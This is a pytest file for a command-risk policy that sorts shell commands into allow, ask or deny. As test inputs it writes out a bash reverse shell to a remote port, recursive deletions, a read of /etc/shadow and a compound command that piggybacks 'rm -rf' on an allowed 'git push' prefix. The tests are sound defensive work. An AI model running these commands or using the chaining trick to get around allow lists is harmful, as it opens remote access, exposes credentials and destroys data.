from __future__ import annotations

from pathlib import Path

from tools import command_policy


def test_destructive_command_is_denied():
    result = command_policy.decide("rm -rf /tmp/engagement")
    assert result["risk"]["level"] == "high"
    assert result["decision"] == "deny"


def test_reverse_shell_is_denied():
    result = command_policy.decide("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")
    assert result["decision"] == "deny"


def test_scanner_is_ask():
    result = command_policy.decide("nmap -sV example.com")
    assert result["risk"]["level"] == "medium"
    assert result["decision"] == "ask"


def test_safe_command_is_allow_without_prefix():
    result = command_policy.decide("curl https://example.com/")
    assert result["risk"]["level"] == "low"
    assert result["decision"] == "allow"


def test_prefix_allows_exact_simple_command():
    result = command_policy.decide("git push --force", ["git push"])
    assert result["matched_prefix"] == "git push"
    assert result["decision"] == "allow"


def test_prefix_does_not_inherit_compound_command():
    result = command_policy.decide("git push && rm -rf /tmp/x", ["git push"])
    assert result["matched_prefix"] == ""
    assert result["decision"] == "deny"


def test_prefix_does_not_inherit_wrapper():
    result = command_policy.decide("sudo git push", ["git push"])
    assert result["matched_prefix"] == ""
    assert result["decision"] == "ask"


def test_prefix_does_not_inherit_redirection():
    result = command_policy.decide("git push > /tmp/out", ["git push"])
    assert result["matched_prefix"] == ""
    assert result["decision"] == "ask"


def test_sensitive_path_is_high():
    result = command_policy.decide("cat /etc/shadow")
    assert result["risk"]["level"] == "high"
    assert result["decision"] == "deny"


def test_scan_file_reports_high_risk_fences(tmp_path):
    task = tmp_path / "task.md"
    task.write_text("""
# Task

```bash
curl https://example.com/
rm -rf /tmp/engagement
nmap -sV example.com
```
""")
    results = command_policy.scan_file(task)
    assert len(results) == 1
    assert results[0]["line"] == 6
    assert "rm -rf" in results[0]["command"]


def test_task_validator_warns_on_high_risk_command():
    from tools.task_validator import ValidationResult, check_command_risk

    result = ValidationResult()
    check_command_risk("```bash\nrm -rf /tmp/engagement\n```", result)
    assert result.warnings
    assert "High-risk command" in result.warnings[0]


def test_cli_check_exit_codes(capsys):
    assert command_policy.main(["check", "--command", "rm -rf /tmp/x"]) == 3
    assert command_policy.main(["check", "--command", "git push --force", "--prefix", "git push"]) == 0
